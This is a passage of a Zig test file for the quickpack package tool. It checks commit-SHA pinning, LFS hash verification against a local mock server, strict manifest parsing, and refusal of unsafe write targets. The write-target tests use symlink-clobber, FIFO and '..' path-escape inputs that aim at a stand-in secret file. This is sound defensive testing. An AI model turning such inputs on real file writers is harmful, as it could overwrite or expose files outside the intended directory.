        try std.testing.expectError(error.UnpinnedLockEntry, manifest.validateLockedPin(&lf_missing.sections.items[0].entries.items[0]));

        var lf_branch = try manifest.Lockfile.decodeForReader(alloc, valid_lock_yaml);
        defer lf_branch.deinit();
        if (lf_branch.sections.items[0].entries.items[0].commit) |old_c| alloc.free(old_c);
        lf_branch.sections.items[0].entries.items[0].commit = try alloc.dupe(u8, "main");
        try std.testing.expectError(error.UnpinnedLockEntry, manifest.validateLockedPin(&lf_branch.sections.items[0].entries.items[0]));

        // `resolution.preflight` refuses the locked entry without a full commit SHA.
        const r24_triple: manifest.TargetTriple = .{ .backend = "metal", .os = "macos", .arch = "arm64" };
        try std.testing.expectError(
            error.UnpinnedLockEntry,
            resolution.preflight(io, &lf_branch, &lf_branch.sections.items[0], &m_locked, r24_triple, sha64[0..64].*, false, null, false),
        );
        // `fetcher.bindEdgeReplay` and `fetcher.installManifestDeps` refuse the bad locked entry
        // instead of falling back to `rev: main`.
        const sec_view: manifest.Lockfile = .{ .allocator = alloc, .entries = lf_branch.sections.items[0].entries };
        try std.testing.expectError(
            fetcher.FetchError.UnpinnedLockEntry,
            fetcher.bindEdgeReplay(alloc, &sec_view, &m_locked.deps.items[0], remote_base_id, "root:r24"),
        );
        try std.testing.expectError(
            fetcher.FetchError.UnpinnedLockEntry,
            fetcher.installManifestDeps(alloc, io, &m_locked, &lf_branch, &.{}, "metal", .{
                .allow_resolution = false,
                .target_triple = r24_triple,
            }),
        );
    }
}

test "quickpack.fetcher: R24 hf LFS oid verification, empty-tree refusal, commit persistence, and lock resolution" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root);

    const commit_a = "1111111111111111111111111111111111111111";
    const commit_b = "2222222222222222222222222222222222222222";
    const port_file = try std.fmt.allocPrint(alloc, "{s}/port.txt", .{root});
    defer alloc.free(port_file);
    const server_py = try std.fmt.allocPrint(alloc, "{s}/hf_server.py", .{root});
    defer alloc.free(server_py);

    const script =
        \\import hashlib, http.server, json, os, socketserver, sys
        \\port_file = sys.argv[1]
        \\COMMIT_A = "1111111111111111111111111111111111111111"
        \\COMMIT_B = "2222222222222222222222222222222222222222"
        \\LIC = b"SPDX-License-Identifier" b": MIT\n"
        \\GOOD = b"weight-bytes-v1\n"
        \\GOOD_SHA = hashlib.sha256(GOOD).hexdigest()
        \\MOVED = b"weight-bytes-v2-moved\n"
        \\MOVED_SHA = hashlib.sha256(MOVED).hexdigest()
        \\state = {"main": COMMIT_A}
        \\
        \\class H(http.server.BaseHTTPRequestHandler):
        \\    def log_message(self, fmt, *args): pass
        \\    def send_raw(self, code, data, ctype="application/octet-stream"):
        \\        self.send_response(code)
        \\        self.send_header("Content-Type", ctype)
        \\        self.send_header("Content-Length", str(len(data)))
        \\        self.end_headers()
        \\        self.wfile.write(data)
        \\    def do_GET(self):
        \\        p = self.path.split("?", 1)[0]
        \\        if p == "/__move_main__":
        \\            state["main"] = COMMIT_B
        \\            return self.send_raw(200, b"ok")
        \\        if p == "/api/models/org/good/revision/main":
        \\            return self.send_raw(200, json.dumps({"sha": state["main"]}).encode(), "application/json")
        \\        if p == f"/api/models/org/good/tree/{COMMIT_A}":
        \\            body = [
        \\                {"type": "file", "path": "LICENSE"},
        \\                {"type": "file", "path": "model.bin", "lfs": {"oid": GOOD_SHA}},
        \\            ]
        \\            return self.send_raw(200, json.dumps(body).encode(), "application/json")
        \\        if p == f"/api/models/org/good/tree/{COMMIT_B}":
        \\            body = [
        \\                {"type": "file", "path": "LICENSE"},
        \\                {"type": "file", "path": "model.bin", "lfs": {"oid": MOVED_SHA}},
        \\            ]
        \\            return self.send_raw(200, json.dumps(body).encode(), "application/json")
        \\        if p == f"/org/good/resolve/{COMMIT_A}/LICENSE" or p == f"/org/good/resolve/{COMMIT_B}/LICENSE":
        \\            return self.send_raw(200, LIC)
        \\        if p == f"/org/good/resolve/{COMMIT_A}/model.bin":
        \\            return self.send_raw(200, GOOD)
        \\        if p == f"/org/good/resolve/{COMMIT_B}/model.bin":
        \\            return self.send_raw(200, MOVED)
        \\        if p == f"/api/models/org/bad_oid/tree/{COMMIT_A}":
        \\            body = [
        \\                {"type": "file", "path": "LICENSE"},
        \\                {"type": "file", "path": "model.bin", "lfs": {"oid": "0" * 64}},
        \\            ]
        \\            return self.send_raw(200, json.dumps(body).encode(), "application/json")
        \\        if p == f"/org/bad_oid/resolve/{COMMIT_A}/LICENSE":
        \\            return self.send_raw(200, LIC)
        \\        if p == f"/org/bad_oid/resolve/{COMMIT_A}/model.bin":
        \\            return self.send_raw(200, GOOD)
        \\        if p == f"/api/models/org/missing_oid/tree/{COMMIT_A}":
        \\            body = [
        \\                {"type": "file", "path": "LICENSE"},
        \\                {"type": "file", "path": "model.bin", "lfs": {}},
        \\            ]
        \\            return self.send_raw(200, json.dumps(body).encode(), "application/json")
        \\        if p == f"/org/missing_oid/resolve/{COMMIT_A}/LICENSE":
        \\            return self.send_raw(200, LIC)
        \\        if p == f"/org/missing_oid/resolve/{COMMIT_A}/model.bin":
        \\            return self.send_raw(200, GOOD)
        \\        if p == f"/api/models/org/empty/tree/{COMMIT_A}":
        \\            return self.send_raw(200, b"[]", "application/json")
        \\        return self.send_raw(404, b"not found")
        \\
        \\class FastHTTPServer(http.server.ThreadingHTTPServer):
        \\    def server_bind(self):
        \\        socketserver.TCPServer.server_bind(self)
        \\        self.server_name = "127.0.0.1"
        \\        self.server_port = self.server_address[1]
        \\
        \\srv = FastHTTPServer(("127.0.0.1", 0), H)
        \\with open(port_file + ".tmp", "w") as f:
        \\    f.write(str(srv.server_address[1]) + "\n")
        \\os.replace(port_file + ".tmp", port_file)
        \\srv.serve_forever()
        \\
    ;
    try tmp.dir.writeFile(io, .{ .sub_path = "hf_server.py", .data = script });

    var child = try std.process.spawn(io, .{
        .argv = &.{ "python3", server_py, port_file },
        .stdin = .ignore,
        .stdout = .ignore,
        .stderr = .inherit,
    });
    defer {
        child.kill(io);
    }

    const port = try test_port.waitForPortFile(alloc, io, port_file);
    const base_url = try std.fmt.allocPrint(alloc, "http://127.0.0.1:{d}", .{port});
    defer alloc.free(base_url);
    const store = try std.fmt.allocPrint(alloc, "{s}/store", .{root});
    defer alloc.free(store);

    // 1. Valid 40-hex commit + matching LFS oid -> passes, persists 40-hex `commit` and v2 digest.
    {
        var dep: manifest.DepSpec = .{
            .name = try alloc.dupe(u8, "good_hf"),
            .kind = .weight,
            .source = .hf,
            .repo = try alloc.dupe(u8, "org/good"),
            .rev = try alloc.dupe(u8, commit_a),
        };
        defer dep.deinit(alloc);
        var le = try fetcher.installDepWithOptions(alloc, io, &dep, "metal", .{
            .target_triple = manifest.TargetTriple{ .backend = "metal", .os = "macos", .arch = "arm64" },
            .store_root = store,
            .hf_api_base = base_url,
        });
        defer le.deinit(alloc);
        try std.testing.expectEqualStrings(commit_a, le.commit.?);
        _ = try manifest.validateLockedPin(&le);
    }

    // 2. Mismatched LFS oid -> HashMismatch (disabling LFS oid check breaks this test).
    {
        var dep: manifest.DepSpec = .{
            .name = try alloc.dupe(u8, "bad_oid"),
            .kind = .weight,
            .source = .hf,
            .repo = try alloc.dupe(u8, "org/bad_oid"),
            .rev = try alloc.dupe(u8, commit_a),
        };
        defer dep.deinit(alloc);
        try std.testing.expectError(
            fetcher.FetchError.HashMismatch,
            fetcher.installDepWithOptions(alloc, io, &dep, "metal", .{
                .target_triple = manifest.TargetTriple{ .backend = "metal", .os = "macos", .arch = "arm64" },
                .store_root = store,
                .hf_api_base = base_url,
            }),
        );
    }

    // 3. LFS object with missing oid -> HashMismatch (fail closed, never skips verification).
    {
        var dep: manifest.DepSpec = .{
            .name = try alloc.dupe(u8, "missing_oid"),
            .kind = .weight,
            .source = .hf,
            .repo = try alloc.dupe(u8, "org/missing_oid"),
            .rev = try alloc.dupe(u8, commit_a),
        };
        defer dep.deinit(alloc);
        try std.testing.expectError(
            fetcher.FetchError.HashMismatch,
            fetcher.installDepWithOptions(alloc, io, &dep, "metal", .{
                .target_triple = manifest.TargetTriple{ .backend = "metal", .os = "macos", .arch = "arm64" },
                .store_root = store,
                .hf_api_base = base_url,
            }),
        );
    }

    // 4. Empty tree (`matched_files == 0`, no subdir) -> IoFailed.
    {
        var dep: manifest.DepSpec = .{
            .name = try alloc.dupe(u8, "empty_hf"),
            .kind = .weight,
            .source = .hf,
            .repo = try alloc.dupe(u8, "org/empty"),
            .rev = try alloc.dupe(u8, commit_a),
        };
        defer dep.deinit(alloc);
        try std.testing.expectError(
            fetcher.FetchError.IoFailed,
            fetcher.installDepWithOptions(alloc, io, &dep, "metal", .{
                .target_triple = manifest.TargetTriple{ .backend = "metal", .os = "macos", .arch = "arm64" },
                .store_root = store,
                .hf_api_base = base_url,
            }),
        );
    }

    // 5. `allow_resolution = true` (`qpk lock`) resolves `rev: main` -> 40-hex commit_a;
    //    after `main` moves to commit_b, locked install honors commit_a and ignores moved `main`.
    {
        var m_hf = try manifest.Manifest.parseFromYaml(alloc,
            \\package:
            \\  name: hf_lock_test
            \\  version: 0.1.0
            \\  license: MIT
            \\weights:
            \\  locked_hf:
            \\    source: hf
            \\    repo: org/good
            \\    rev: main
            \\
        );
        defer m_hf.deinit();

        var snap_lf = manifest.Lockfile.init(alloc);
        defer snap_lf.deinit();
        _ = try fetcher.installManifestDeps(alloc, io, &m_hf, &snap_lf, &.{}, "metal", .{
            .target_triple = manifest.TargetTriple{ .backend = "metal", .os = "macos", .arch = "arm64" },
            .store_root = store,
            .hf_api_base = base_url,
            .allow_resolution = true,
        });
        const locked_entry = snap_lf.sections.items[0].findEntry("locked_hf").?;
        try std.testing.expectEqualStrings(commit_a, locked_entry.commit.?);
        const locked_sha = try alloc.dupe(u8, locked_entry.sha256);
        defer alloc.free(locked_sha);

        // Move remote `main` to commit_b.
        const move_url = try std.fmt.allocPrint(alloc, "{s}/__move_main__", .{base_url});
        defer alloc.free(move_url);
        const mv_res = try std.process.run(alloc, io, .{ .argv = &.{ "curl", "-fsSL", "--noproxy", "127.0.0.1", move_url } });
        defer alloc.free(mv_res.stdout);
        defer alloc.free(mv_res.stderr);

        // Re-install with v3 snapshot and `allow_resolution = false`: stays at commit_a!
        const store2 = try std.fmt.allocPrint(alloc, "{s}/store2", .{root});
        defer alloc.free(store2);
        var replay_lf = try snap_lf.clone(alloc);
        defer replay_lf.deinit();
        _ = try fetcher.installManifestDeps(alloc, io, &m_hf, &replay_lf, &.{}, "metal", .{
            .target_triple = manifest.TargetTriple{ .backend = "metal", .os = "macos", .arch = "arm64" },
            .store_root = store2,
            .hf_api_base = base_url,
            .allow_resolution = false,
        });
        const replayed = replay_lf.sections.items[0].findEntry("locked_hf").?;
        try std.testing.expectEqualStrings(commit_a, replayed.commit.?);
        try std.testing.expectEqualStrings(locked_sha, replayed.sha256);

        // Explicit `allow_update = true` (`qpk update`) resolves moved `main` -> commit_b.
        const store3 = try std.fmt.allocPrint(alloc, "{s}/store3", .{root});
        defer alloc.free(store3);
        var update_lf = try snap_lf.clone(alloc);
        defer update_lf.deinit();
        _ = try fetcher.installManifestDeps(alloc, io, &m_hf, &update_lf, &.{}, "metal", .{
            .target_triple = manifest.TargetTriple{ .backend = "metal", .os = "macos", .arch = "arm64" },
            .store_root = store3,
            .hf_api_base = base_url,
            .allow_update = true,
            .allow_resolution = true,
        });
        const updated = update_lf.sections.items[0].findEntry("locked_hf").?;
        try std.testing.expectEqualStrings(commit_b, updated.commit.?);
        try std.testing.expect(!std.mem.eql(u8, locked_sha, updated.sha256));
    }
}

test "quickpack.fetcher: verifyGeneration enforces full commit SHA via validateLockedPin" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root);
    const store = try std.fmt.allocPrint(alloc, "{s}/store", .{root});
    defer alloc.free(store);
    const pkg_dir = try std.fmt.allocPrint(alloc, "{s}/libs/remote_dep", .{store});
    defer alloc.free(pkg_dir);

    try std.Io.Dir.cwd().createDirPath(io, pkg_dir);
    const data_path = try std.fmt.allocPrint(alloc, "{s}/data.txt", .{pkg_dir});
    defer alloc.free(data_path);
    try std.Io.Dir.cwd().writeFile(io, .{ .sub_path = data_path, .data = "hello\n" });
    const raw_hex = try fetcher.sha256Path(alloc, pkg_dir);
    const v2_digest = try manifest.formatTreeDigestV2(alloc, &raw_hex);
    defer alloc.free(v2_digest);

    var lf = manifest.Lockfile.init(alloc);
    defer lf.deinit();
    try lf.entries.append(alloc, .{
        .name = try alloc.dupe(u8, "remote_dep"),
        .kind = .lib,
        .source = .github,
        .resolved = try alloc.dupe(u8, "git+https://github.com/org/remote_dep.git@main"),
        .sha256 = try alloc.dupe(u8, v2_digest),
        .commit = null,
    });

    // Missing commit on remote entry MUST fail closed even when sha256-tree-v2 matches on disk.
    try std.testing.expectError(error.UnpinnedLockEntry, fetcher.verifyGeneration(alloc, store, &lf));

    // Branch name instead of full commit SHA MUST also fail closed.
    lf.entries.items[0].commit = try alloc.dupe(u8, "main");
    try std.testing.expectError(error.UnpinnedLockEntry, fetcher.verifyGeneration(alloc, store, &lf));

    // Full 40-hex commit SHA passes generation verification.
    alloc.free(lf.entries.items[0].commit.?);
    lf.entries.items[0].commit = try alloc.dupe(u8, "0123456789abcdef0123456789abcdef01234567");
    try fetcher.verifyGeneration(alloc, store, &lf);
}

test "quickpack.fetcher: writeNoticesFile refuses symlink target, symlinked parent dir, and non-regular files" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root);

    try tmp.dir.createDirPath(io, "outside");
    try tmp.dir.writeFile(io, .{ .sub_path = "outside/secret.txt", .data = "EXTERNAL-SECRET\n" });

    // 1. Direct symlink at the target path: write must fail closed and leave the target intact.
    const link_path = try std.fmt.allocPrintSentinel(alloc, "{s}/THIRD_PARTY_NOTICES.md", .{root}, 0);
    defer alloc.free(link_path);
    try std.testing.expectEqual(@as(c_int, 0), std.c.symlink("outside/secret.txt", link_path.ptr));
    const rel_link = try std.fmt.allocPrint(alloc, "{s}/THIRD_PARTY_NOTICES.md", .{root});
    defer alloc.free(rel_link);
    try std.testing.expectError(
        fsopen.Error.IsSymlink,
        fetcher.writeNoticesFile(alloc, rel_link, "# Third-Party Software Notices\n"),
    );
    const secret_after = try tmp.dir.readFileAlloc(io, "outside/secret.txt", alloc, .limited(4096));
    defer alloc.free(secret_after);
    try std.testing.expectEqualStrings("EXTERNAL-SECRET\n", secret_after);

    // 1b. Dangling symlink at the target path: refuse and do not create the outside target.
    const dangling_link = try std.fmt.allocPrintSentinel(alloc, "{s}/DANGLING.md", .{root}, 0);
    defer alloc.free(dangling_link);
    try std.testing.expectEqual(@as(c_int, 0), std.c.symlink("outside/dangling_target.md", dangling_link.ptr));
    const dangling_path = try std.fmt.allocPrint(alloc, "{s}/DANGLING.md", .{root});
    defer alloc.free(dangling_path);
    try std.testing.expectError(
        fsopen.Error.IsSymlink,
        fetcher.writeNoticesFile(alloc, dangling_path, "x\n"),
    );
    try std.testing.expectError(error.FileNotFound, tmp.dir.statFile(io, "outside/dangling_target.md", .{}));

    // 2. Symlinked parent directory component: write must fail closed and not create the file
    //    inside the external directory.
    const dir_link = try std.fmt.allocPrintSentinel(alloc, "{s}/outlink", .{root}, 0);
    defer alloc.free(dir_link);
    try std.testing.expectEqual(@as(c_int, 0), std.c.symlink("outside", dir_link.ptr));
    const via_dir_link = try std.fmt.allocPrint(alloc, "{s}/outlink/notices.md", .{root});
    defer alloc.free(via_dir_link);
    try std.testing.expectError(
        fsopen.Error.IsSymlink,
        fetcher.writeNoticesFile(alloc, via_dir_link, "# Third-Party Software Notices\n"),
    );
    try std.testing.expectError(error.FileNotFound, tmp.dir.statFile(io, "outside/notices.md", .{}));

    // 3. Target path is a directory or special file: fail closed.
    try tmp.dir.createDirPath(io, "is_a_dir");
    const dir_target = try std.fmt.allocPrint(alloc, "{s}/is_a_dir", .{root});
    defer alloc.free(dir_target);
    try std.testing.expectError(fsopen.Error.NotRegular, fetcher.writeNoticesFile(alloc, dir_target, "x"));

    // 3b. FIFO at the target path: refused immediately and never opened.
    const c_fifo = struct {
        extern "c" fn mkfifo(path: [*:0]const u8, mode: std.c.mode_t) c_int;
    };
    const fifo_path_z = try std.fmt.allocPrintSentinel(alloc, "{s}/trap.fifo", .{root}, 0);
    defer alloc.free(fifo_path_z);
    try std.testing.expectEqual(@as(c_int, 0), c_fifo.mkfifo(fifo_path_z.ptr, 0o600));
    const fifo_path = try std.fmt.allocPrint(alloc, "{s}/trap.fifo", .{root});
    defer alloc.free(fifo_path);
    try std.testing.expectError(fsopen.Error.NotRegular, fetcher.writeNoticesFile(alloc, fifo_path, "x"));

    // 4. Parent component '..' is refused.
    try std.testing.expectError(fsopen.Error.PathEscape, fetcher.writeNoticesFile(alloc, "sub/../x.md", "x"));

    // 5. Regular file is written normally (atomic temp + rename replacement).
    const ok_path = try std.fmt.allocPrint(alloc, "{s}/notices.md", .{root});
    defer alloc.free(ok_path);
    try fetcher.writeNoticesFile(alloc, ok_path, "first\n");
    try fetcher.writeNoticesFile(alloc, ok_path, "second\n");
    const got = try tmp.dir.readFileAlloc(io, "notices.md", alloc, .limited(4096));
    defer alloc.free(got);
    try std.testing.expectEqualStrings("second\n", got);

    // 6. Absolute path under the temp tree: parent is opened normally (so macOS `/var` and
    //    `/tmp` OS symlinks resolve), while a symlink at the final target is still refused.
    const cwd = try std.process.currentPathAlloc(io, alloc);
    defer alloc.free(cwd);
    const abs_ok = try std.fmt.allocPrint(alloc, "{s}/{s}/abs_notices.md", .{ cwd, root });
    defer alloc.free(abs_ok);
    try fetcher.writeNoticesFile(alloc, abs_ok, "abs-regular\n");
    const abs_ok_read = try tmp.dir.readFileAlloc(io, "abs_notices.md", alloc, .limited(4096));
    defer alloc.free(abs_ok_read);
    try std.testing.expectEqualStrings("abs-regular\n", abs_ok_read);

    const abs_link_target = try std.fmt.allocPrintSentinel(alloc, "{s}/{s}/ABS_LINK.md", .{ cwd, root }, 0);
    defer alloc.free(abs_link_target);
    try std.testing.expectEqual(@as(c_int, 0), std.c.symlink("outside/secret.txt", abs_link_target.ptr));
    const abs_link = try std.fmt.allocPrint(alloc, "{s}/{s}/ABS_LINK.md", .{ cwd, root });
    defer alloc.free(abs_link);
    try std.testing.expectError(fsopen.Error.IsSymlink, fetcher.writeNoticesFile(alloc, abs_link, "x\n"));
    const abs_secret_after = try tmp.dir.readFileAlloc(io, "outside/secret.txt", alloc, .limited(4096));
    defer alloc.free(abs_secret_after);
    try std.testing.expectEqualStrings("EXTERNAL-SECRET\n", abs_secret_after);
}

test "fsopen (#451): recipe.loadFromFile and loadDeviceProfileFile refuse FIFO without blocking" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root);

    const fifo_path = try std.fmt.allocPrint(alloc, "{s}/trap.yaml", .{root});
    defer alloc.free(fifo_path);
    const fifo_z = try alloc.dupeSentinel(u8, fifo_path, 0);
    defer alloc.free(fifo_z);
    const c_fn = struct {
        extern "c" fn mkfifo(path: [*:0]const u8, mode: std.c.mode_t) c_int;
        extern "c" fn usleep(usec: u32) c_int;
    };
    try std.testing.expectEqual(@as(c_int, 0), c_fn.mkfifo(fifo_z.ptr, 0o600));

    const WCtx = struct {
        path_z: [*:0]const u8,
        done: std.atomic.Value(bool) = .init(false),
        rescued: std.atomic.Value(bool) = .init(false),
    };
    var wctx: WCtx = .{ .path_z = fifo_z.ptr };
    const t = try std.Thread.spawn(.{}, struct {
        fn run(ctx: *WCtx) void {
            var i: usize = 0;
            while (i < 200) : (i += 1) {
                if (ctx.done.load(.acquire)) return;
                _ = c_fn.usleep(10_000);
            }
            if (ctx.done.load(.acquire)) return;
            ctx.rescued.store(true, .release);
            const fd = std.posix.openatZ(std.posix.AT.FDCWD, ctx.path_z, .{ .ACCMODE = .WRONLY, .NONBLOCK = true }, 0) catch return;
            _ = std.c.close(fd);
        }
    }.run, .{&wctx});

    var owned: recipe.OwnedHostProbe = .{
        .endpoint = try alloc.dupe(u8, "cpu"),
        .device = try alloc.dupe(u8, "dev-a"),
    };
    defer owned.deinit(alloc);
    try std.testing.expectError(fsopen.Error.NotRegular, recipe.loadDeviceProfileFile(alloc, io, fifo_path, &owned, true, null));

    wctx.done.store(true, .release);
    t.join();
    try std.testing.expect(!wctx.rescued.load(.acquire));
}

test "quickpack.runner: qpk run exports dep env and entrypoints only for dependencies matching active endpoint" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;
    const runner = @import("runner.zig");
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root);

    // Project manifest: one dep restricted to `metal` (with entrypoints), one unrestricted dep
    // (`cpu` matches all endpoints), and one dep restricted to `cuda`.
    const manifest_yaml =
        \\package:
        \\  name: runner-consumer
        \\  version: 0.1.0
        \\scripts:
        \\  dump: 'env | sort > dump.env'
        \\kernels:
        \\  turbonax:
        \\    source: path
        \\    path: ./fixtures/turbonax
        \\    endpoints: [metal]
        \\    entrypoints:
        \\      metal:
        \\        library: zig-out/lib/libturbonax.dylib
        \\        symbol: qs_plugin_init
        \\libs:
        \\  commonlib:
        \\    source: path
        \\    path: ./fixtures/commonlib
        \\    entrypoints:
        \\      cpu:
        \\        library: zig-out/lib/libcommonlib.so
        \\        symbol: qs_common_init
        \\  cudalib:
        \\    source: path
        \\    path: ./fixtures/cudalib
        \\    endpoints: [cuda]
        \\    entrypoints:
        \\      cuda:
        \\        library: zig-out/lib/libcudalib.so
        \\        symbol: qs_cuda_init
        \\
    ;
    try tmp.dir.writeFile(io, .{ .sub_path = "quickpack.yaml", .data = manifest_yaml });
    var m = try manifest.Manifest.parseFromYaml(alloc, manifest_yaml);
    defer m.deinit();

    const cwd = try std.process.currentPathAlloc(io, alloc);
    defer alloc.free(cwd);
    const project_dir = try std.fmt.allocPrint(alloc, "{s}/{s}", .{ cwd, root });
    defer alloc.free(project_dir);
    const group = try alloc.dupeSentinel(u8, project_dir, 0);
    defer alloc.free(group);
    try std.testing.expectEqual(@as(c_int, 0), std.c.chdir(group.ptr));
    defer _ = std.c.chdir(cwd.ptr);

    var env = std.process.Environ.Map.init(alloc);
    defer env.deinit();
    try env.put("HOME", root);

    // Run `qpk run --endpoint cpu dump`: only deps matching `cpu` may be exported.
    const rc = try runner.runScriptWithOverrides(alloc, io, &env, .{ .home = .{ .home = root } }, &m, "dump", &.{}, "cpu", null);
    try std.testing.expectEqual(@as(u8, 0), rc);

    const dump_path = try std.fmt.allocPrint(alloc, "{s}/dump.env", .{project_dir});
    defer alloc.free(dump_path);
    const dump = try std.Io.Dir.cwd().readFileAlloc(io, dump_path, alloc, .limited(256 * 1024));
    defer alloc.free(dump);

    // Control: the dep matching `cpu` IS exported (and resolves its entrypoint).
    try std.testing.expect(envHasKey(dump, "QPK_LIB_COMMONLIB"));
    try std.testing.expect(envHasKey(dump, "QPK_ENTRY_COMMONLIB_LIB"));
    try std.testing.expect(envHasKey(dump, "QPK_ENTRY_COMMONLIB_SYMBOL"));
    // Excluded deps: restricted to `metal` / `cuda`, so none of their vars may be exported.
    try std.testing.expect(!envHasKey(dump, "QPK_KERNEL_TURBONAX"));
    try std.testing.expect(!envHasKey(dump, "QPK_ENTRY_TURBONAX_LIB"));
    try std.testing.expect(!envHasKey(dump, "QPK_ENTRY_TURBONAX_SYMBOL"));
    try std.testing.expect(!envHasKey(dump, "QPK_LIB_CUDALIB"));
    try std.testing.expect(!envHasKey(dump, "QPK_ENTRY_CUDALIB_LIB"));
    try std.testing.expect(!envHasKey(dump, "QPK_ENTRY_CUDALIB_SYMBOL"));

    // With no explicit endpoint, a device profile selecting `cuda` (via QPK_DEVICE) must
    // feed both QPK_ENDPOINT and the dep filter through the same probe owner as `qpk install`.
    const cuda_profile =
        \\schema_version: 1
        \\device_id: test-cuda-gpu
        \\vendor: nvidia
        \\os: linux
        \\arch: x86_64
        \\endpoints: [cuda]
        \\
    ;
    try tmp.dir.writeFile(io, .{ .sub_path = "cuda-device.yaml", .data = cuda_profile });
    const cuda_profile_path = try std.fmt.allocPrint(alloc, "{s}/cuda-device.yaml", .{project_dir});
    defer alloc.free(cuda_profile_path);

    var cuda_env = std.process.Environ.Map.init(alloc);
    defer cuda_env.deinit();
    try cuda_env.put("HOME", root);
    try cuda_env.put(declaration.DEVICE_VAR, cuda_profile_path);

    const cuda_rc = try runner.runScript(alloc, io, &cuda_env, .{ .target = .{ .device = cuda_profile_path }, .home = .{ .home = root } }, &m, "dump", &.{});
    try std.testing.expectEqual(@as(u8, 0), cuda_rc);

    const cuda_dump = try std.Io.Dir.cwd().readFileAlloc(io, dump_path, alloc, .limited(256 * 1024));
    defer alloc.free(cuda_dump);

    try std.testing.expect(envHasLine(cuda_dump, "QPK_ENDPOINT=cuda"));
    try std.testing.expect(envHasLine(cuda_dump, "QPK_DEVICE_ID=test-cuda-gpu"));
    const expected_dev_line = try std.fmt.allocPrint(alloc, "QPK_DEVICE={s}", .{cuda_profile_path});
    defer alloc.free(expected_dev_line);
    try std.testing.expect(envHasLine(cuda_dump, expected_dev_line));
    try std.testing.expect(envHasKey(cuda_dump, "QPK_LIB_CUDALIB"));
    try std.testing.expect(envHasKey(cuda_dump, "QPK_ENTRY_CUDALIB_LIB"));
    try std.testing.expect(envHasKey(cuda_dump, "QPK_ENTRY_CUDALIB_SYMBOL"));
    try std.testing.expect(envHasKey(cuda_dump, "QPK_LIB_COMMONLIB"));
    try std.testing.expect(!envHasKey(cuda_dump, "QPK_KERNEL_TURBONAX"));
    try std.testing.expect(!envHasKey(cuda_dump, "QPK_ENTRY_TURBONAX_LIB"));
    try std.testing.expect(!envHasKey(cuda_dump, "QPK_ENTRY_TURBONAX_SYMBOL"));
}

fn envHasKey(text: []const u8, key: []const u8) bool {
    var it = std.mem.splitScalar(u8, text, '\n');
    while (it.next()) |line| {
        if (std.mem.startsWith(u8, line, key) and line.len > key.len and line[key.len] == '=') return true;
    }
    return false;
}

fn envHasLine(text: []const u8, want: []const u8) bool {
    var it = std.mem.splitScalar(u8, text, '\n');
    while (it.next()) |line| {
        if (std.mem.eql(u8, line, want)) return true;
    }
    return false;
}

test "qsyaml: strict manifest, adapter, and recipe decoding (D3, D7, M01/M05/M06/M07/M11/M13/R17)" {
    const alloc = std.testing.allocator;

    // Empty / blank / comment-only manifests are refused (no silent default).
    try std.testing.expectError(error.InvalidManifest, manifest.Manifest.parseFromYaml(alloc, ""));
    try std.testing.expectError(error.InvalidManifest, manifest.Manifest.parseFromYaml(alloc, "   \n# comment only\n"));

    // M01: document end marker refused.
    try std.testing.expectError(error.MultipleDocuments, manifest.Manifest.parseFromYaml(alloc, "package:\n  name: demo\n...\n"));

    // M05: unquoted numeric version refused (not silently defaulted to 0.1.0).
    try std.testing.expectError(error.InvalidManifest, manifest.Manifest.parseFromYaml(alloc, "package:\n  name: demo\n  version: 1\n"));

    // M06: duplicate key refused.
    try std.testing.expectError(error.DuplicateKey, manifest.Manifest.parseFromYaml(alloc, "package:\n  name: a\n  name: b\n"));

    // M07: tab indentation refused.
    try std.testing.expectError(error.TabForbidden, manifest.Manifest.parseFromYaml(alloc, "package:\n\tname: demo\n"));

    // M11 (rev 2.2): block scalar `|` in description is parsed as string.
    {
        var m = try manifest.Manifest.parseFromYaml(alloc, "package:\n  name: demo\n  description: |\n    line one\n    line two\n");
        defer m.deinit();
        try std.testing.expectEqualStrings("line one\nline two\n", m.description.?);
    }

    // M13: unquoted integer name refused (not silently defaulted to quicksilver-app).
    try std.testing.expectError(error.InvalidManifest, manifest.Manifest.parseFromYaml(alloc, "package:\n  name: 123\n"));

    // D3: unknown/retired keys refused in manifest root (incl. retired `toolchain:`), package, licenses, dep, adapter, and recipe overrides.
    try std.testing.expectError(error.InvalidManifest, manifest.Manifest.parseFromYaml(alloc, "package:\n  name: demo\nfuture_field: true\n"));
    try std.testing.expectError(error.InvalidManifest, manifest.Manifest.parseFromYaml(alloc, "package:\n  name: demo\n  unknown_pkg_key: x\n"));
    try std.testing.expectError(error.InvalidManifest, manifest.Manifest.parseFromYaml(alloc, "package:\n  name: demo\ntoolchain:\n  quicksilver: main\n"));
    try std.testing.expectError(error.InvalidLicensePolicy, manifest.Manifest.parseFromYaml(alloc, "package:\n  name: demo\nlicenses:\n  unknown_pol: true\n"));
    try std.testing.expectError(error.InvalidManifest, manifest.Manifest.parseFromYaml(alloc, "package:\n  name: demo\nlibs:\n  a:\n    source: path\n    path: ./a\n    unknown_dep: 1\n"));
    try std.testing.expectError(error.InvalidManifest, manifest.Manifest.parseFromYaml(alloc, "package:\n  name: demo\nscripts:\n  build: 123\n"));
    try std.testing.expectError(error.InvalidAdapter, adapter.AdapterOverlay.parseFromYaml(alloc, "kind: cmake\nunknown_adapter_key: true\n"));

    // D3 version gates (> supported refused across manifest, lock, adapter).
    try std.testing.expectError(error.InvalidManifest, manifest.Manifest.parseFromYaml(alloc, "schema: 3\npackage:\n  name: demo\n"));
